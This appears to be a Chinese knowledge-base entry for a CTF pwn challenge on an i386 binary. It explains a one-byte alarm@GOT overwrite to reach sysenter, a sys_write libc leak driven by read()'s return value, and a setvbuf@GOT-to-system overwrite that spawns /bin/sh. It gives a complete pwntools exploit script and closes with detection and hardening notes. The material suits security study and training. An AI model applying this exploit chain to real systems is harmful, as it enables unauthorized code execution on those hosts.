---
id: ctf-pwn-i386-alarm-got-lowbyte-sysenter-read-eax-syswrite-setvbuf-system
title: i386 无 libc 泄露：单字节改 alarm@GOT 最低位指向 sysenter（爆破验 libc），用 read() 返回值把 eax 设为 4 调 sys_write 泄 libc，再把 setvbuf@GOT 改成 system 执行 /bin/sh
type: scenario
domain: ctf
path: ctf/pwn
technique: i386-alarm-got-lowbyte-sysenter-read-eax-syswrite-leak-libc
tags:
- ctf
- pwn
- i386
- got-overwrite
- sysenter
- syscall
- libc-leak
- partial-overwrite
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T20:02:16+08:00'
  notes: 已对照原文 i386 栈溢出题脚本核对：i386、爆破 alarm@got 最低字节到 sysenter（原文发 0x2b）、read 返回 4 令 eax=4(sys_write)、pop esi/edi/ebp 与 pop ebx gadget 地址 0x080485d8/0x0804837d、recv(0xc)+recv(4) 泄 libc、libc_base=u32-read 偏移、read 0x10 写 setvbuf@got 后 setvbuf@plt 传 [0, setvbuf@got+4] 调 system('/bin/sh') 均一致。无 sources/source_url，domain 与 path 首段一致，未含赛事/题目名；无版本声明。
url: /docs/ctf/pwn/ctf-pwn-i386-alarm-got-lowbyte-sysenter-read-eax-syswrite-setvbuf-system/
draft: false
kb_aliases:
- alarm GOT 最低位爆破
- 32 位 sysenter
- read 返回值设 eax sys_write
- setvbuf GOT system
- i386 无 libc 泄露
- 单字节改写 GOT
- sysenter 指纹 libc
---

## 一句话结论

32 位 i386 栈溢出题没有直接 libc 泄露时，可先用一次 `read(0, alarm@got, 1)` 只改 `alarm@GOT` 的最低字节（爆破候选值，原文发 `0x2b`），让 `alarm@plt` 跳到 libc 内的 `sysenter` 指令；随后安排一次 `read()` 恰好返回 4（发 4 字节），使 `eax=4`（i386 的 SYS_write），`pop ebx; 1` 设标准输出，再调用 `alarm@plt`（实为 sysenter）走 `sys_write` 泄出含 libc 指针的内存；用泄露值减 `read` 的 libc 偏移得 libc 基址后，把 `setvbuf@GOT` 改写成 `system`，栈布局成 `system("/bin/sh")` 拿 shell。

## 原理

- **局部改写 GOT 最低字节**：`alarm@GOT` 保存 libc 中 `alarm` 的地址。ASLR 仅随机化页以上位，libc 基址低 12 位固定，函数地址低字节只取决于 libc 版本与页内偏移。通过 `read(0, alarm_got, 1)` 只覆写 1 个字节，就能把 `alarm@plt` 的目标改成同一 256 字节页内的另一个地址——原文爆破低字节（脚本示例 `0x2b`），命中 `sysenter` 所在位置即成功；不同 libc 版本中 `sysenter` 的页内偏移不同，能否命中/命中偏移可用来判断远程 libc 版本。
- **`read` 返回值控制 `eax`**：i386 的 `read` 系统调用返回实际读入字节数并存放在 `eax`。32 位 cdecl 下 plts 调用返回后 `eax` 保留返回值：原文在第一次 `read` 后发送 1 字节改写 GOT + 4 字节给第二次 `read`（`read(0, 0x0804A000, 0x100)`），第二次 read 返回 4；接着 `pop ebx; ret` 设 `ebx=1`（stdout），再调用 `alarm@plt`（实为 `sysenter`）→ 执行 `write(1, ecx, edx)`（`ecx`/`edx` 沿用前面 read 的缓冲参数：0x0804A000 / 0x100），把内存泄出。
- **泄露里取 libc**：泄漏数据中先收到 12 字节（截图/脚本 `recv(0xc)`），再读 4 字节为 libc 内 `read` 相关地址；`libc_base = u32(leak) - libc.sym['read']`（原文用本地同版本 32 位 libc 的 read 符号偏移）；有了 libc_base 即得 `system` 地址。
- **改 setvbuf@GOT 为 system 并调用**：原文链尾部安排 `read(0, setvbuf@got, 0x10)`，等待攻击者发送 `p32(system) + "/bin/sh\x00"`；随后调用 `setvbuf@plt` 时 GOT 已变成 `system`，栈上是 `[返回地址=0, 参数1=setvbuf@got+4]`，而 `setvbuf@got+4` 正是刚写入的 `"/bin/sh"` 字符串，于是执行 `system("/bin/sh")`。
- **为什么用 alarm/sysenter**：`alarm` 在 32 位 libc 中常是短实现且 `sysenter` 指令在函数体内或近邻；GOT 低字节改写无需知道 libc 基址即可获得 syscall 入口。需要 Partial RELRO（GOT 可写）且二进制导入了 `alarm`、`read`、`setvbuf`。

## 触发条件

- 32 位 i386 ELF，存在栈溢出/ROP 能力；Partial RELRO（GOT 可写）。
- 程序导入 `alarm`（或其它函数体内含 `sysenter`/`syscall` 的 libc 函数）且有一个可读 1 字节进 GOT 的 `read@plt`。
- 存在可用 gadget：`pop esi; pop edi; pop ebp; ret`（原文 0x080485d8）、`pop ebx; ret`（原文 0x0804837d）等；有 `read@plt`、`setvbuf@plt`、可写入的 BSS（0x0804A000）。
- 远程 libc 版本未给：先用候选 libc 数据库/本地同版本库对照 sysenter 低字节（如 0x2b），爆破尝试直到不崩/泄露成功。
- 无法直接泄露 libc（无 puts/printf 可用或没输出函数）。

## 利用步骤

1. 用 checksec/readelf 确认 i386、Partial RELRO、栈溢出；objdump 找 `pop esi; pop edi; pop ebp; ret`、`pop ebx; ret`、`read@plt`、`alarm@plt`、`setvbuf@plt` 与 GOT 地址。
2. 拼接第一段 ROP：`read@plt` + pop3 + `(0, alarm@got, 1)`（读 1 字节覆盖 alarm GOT）；接着 `read@plt` + pop3 + `(0, 0x0804A000, 0x100)`（布置 bss 并控制返回值为 4）；`pop ebx; 1`；`alarm@plt`（命中后为 sysenter → sys_write）。
3. 发送 payload（填充 40 字节 + 4 字节保存 ebp + flat(rop)）后，先 `send(b'\x2b')` 作为 alarm GOT 低字节候选（不同 libc 需换其他候选循环试）；再 `send(b'\x00'*4)`，使第二个 read 返回 4 → eax=4 → sys_write 泄内存。
4. `recv(0xc)` 跳过前 12 字节，`recv(4)` 取泄露的 libc 指针，`libc_base = u32(leak) - libc.sym['read']`。
5. 继续栈上的 `read@plt`（读 0x10 字节到 setvbuf@got）+ `setvbuf@plt`（栈上放 `0` 和 `setvbuf@got+4`）；发送 `p32(libc_base + libc.sym['system']) + b'/bin/sh\x00'`，read 把它写进 setvbuf@got（前 4 字节为 system 地址，紧接着 /bin/sh），再调用 setvbuf@plt 跳 system("/bin/sh")。
6. 若一次没命中 sysenter 低字节（进程崩/无输出），换下一位候选字节重连重试；命中后记下该低字节偏移可辅助识别远程 libc 版本。

## PoC

原文 exp 的结构（地址为原题地址，需按目标替换）：

```python
from pwn import *
context.update(os='linux', arch='i386')
elf = ELF('./pwn')
libc = ELF('./libc6-i386_2.23-0ubuntu11_amd64.so')

p_esi_edi_ebp_r = 0x080485d8   # pop esi ; pop edi ; pop ebp ; ret
p_ebx_r         = 0x0804837d   # pop ebx ; ret

ropchain = [
    elf.plt['read'], p_esi_edi_ebp_r, 0, elf.got['alarm'], 1,      # read(0, alarm@got, 1)
    elf.plt['read'], p_esi_edi_ebp_r, 0, 0x0804A000, 0x100,         # read(0, bss, 0x100) -> eax=4
    p_ebx_r, 1,                                                      # ebx = 1 (stdout)
    elf.plt['alarm'],                                                # -> sysenter; eax=4 sys_write
    elf.plt['read'], p_esi_edi_ebp_r, 0, elf.got['setvbuf'], 0x10,  # read(0, setvbuf@got, 0x10)
    elf.plt['setvbuf'], 0, elf.got['setvbuf'] + 4,                  # 调用被改成 system 的 setvbuf，参数1= /bin/sh
]

p.send((b'A' * 40 + b'B' * 4 + flat(ropchain)).ljust(0x100, b'\x00'))
p.send(b'\x2b')          # 爆破候选：改 alarm@got 最低字节到 sysenter
p.send(b'\x00' * 4)      # 使第二个 read 返回 4 -> eax=4 (SYS_write)
p.recv(0xc)
libc.address = u32(p.recv(4)) - libc.sym['read']
p.send(p32(libc.sym['system']) + b'/bin/sh\x00')
p.interactive()
```

说明：原文脚本直接写 0x2b；实际需对候选低字节反复重试（远程不同 libc 偏移不同）。偏移 40/4 字节的栈填充量、`libc.sym['read']` 偏移按目标二进制和 libc 调整。

## 变体与关联

- 若程序导入其它函数：`alarm` 之外，任何在 libc 内其函数体/附近含 `sysenter`/`syscall` 且低字节可改的函数（视 libc 反汇编）都可作为 GOT 单字节改写目标。
- `eax` 还可由其它返回值可控的调用设置（read 最直接）；需要执行 `execve` 时把 read 返回值设为 11/59 再配参数寄存器。
- 若知道远程 libc：直接泄露/ret2libc 即可，无需爆破；若提供 libc 文件：按 libc 反汇编确认 `alarm` 低字节与 `sysenter` 偏移（如 `alarm+9` 等）。
- 关联：[[binary-pwn-rop-alarm-got-syscall-ret2csu-orw]]（x86-64 的 alarm GOT 单字节改 syscall + ret2csu ORW）、[[ctf-pwn-canary-zero-alarm-got-syscall-rax-read-execve]]（alarm+5 → syscall + read 返回 59 控 rax execve）、[[binary-pwn-rop-ret2csu-write-got-leak-ret2libc]]。
- 边界：Full RELRO 不可写 GOT；ASLR 页内偏移不稳定或 libc 版本无可用 sysenter 邻接；无 `pop ebx` 等 gadget 或栈长度不足；第二步 read 返回值不是 4（发多/少字节）会导致 syscall 号错。

## 检测与防御

- 修复/加固：Full RELRO + PIE + Canary + NX；不把 `alarm` 等可被局部改写后当 syscall 的函数放进 GOT（或函数体不含 sysenter/syscall 的库）。
- 检测：同一服务短时间大量连接、每次发送不同单字节 GOT 覆写值（低字节爆破特征）；栈上出现 read→sys_write 的 syscall 序列；进程 GOT 被改写到 libc 代码段中间地址。
- 防御：不要依赖“没有输出函数”作为安全边界；限制连接频率；确保 libc 版本固定/服务端校验。
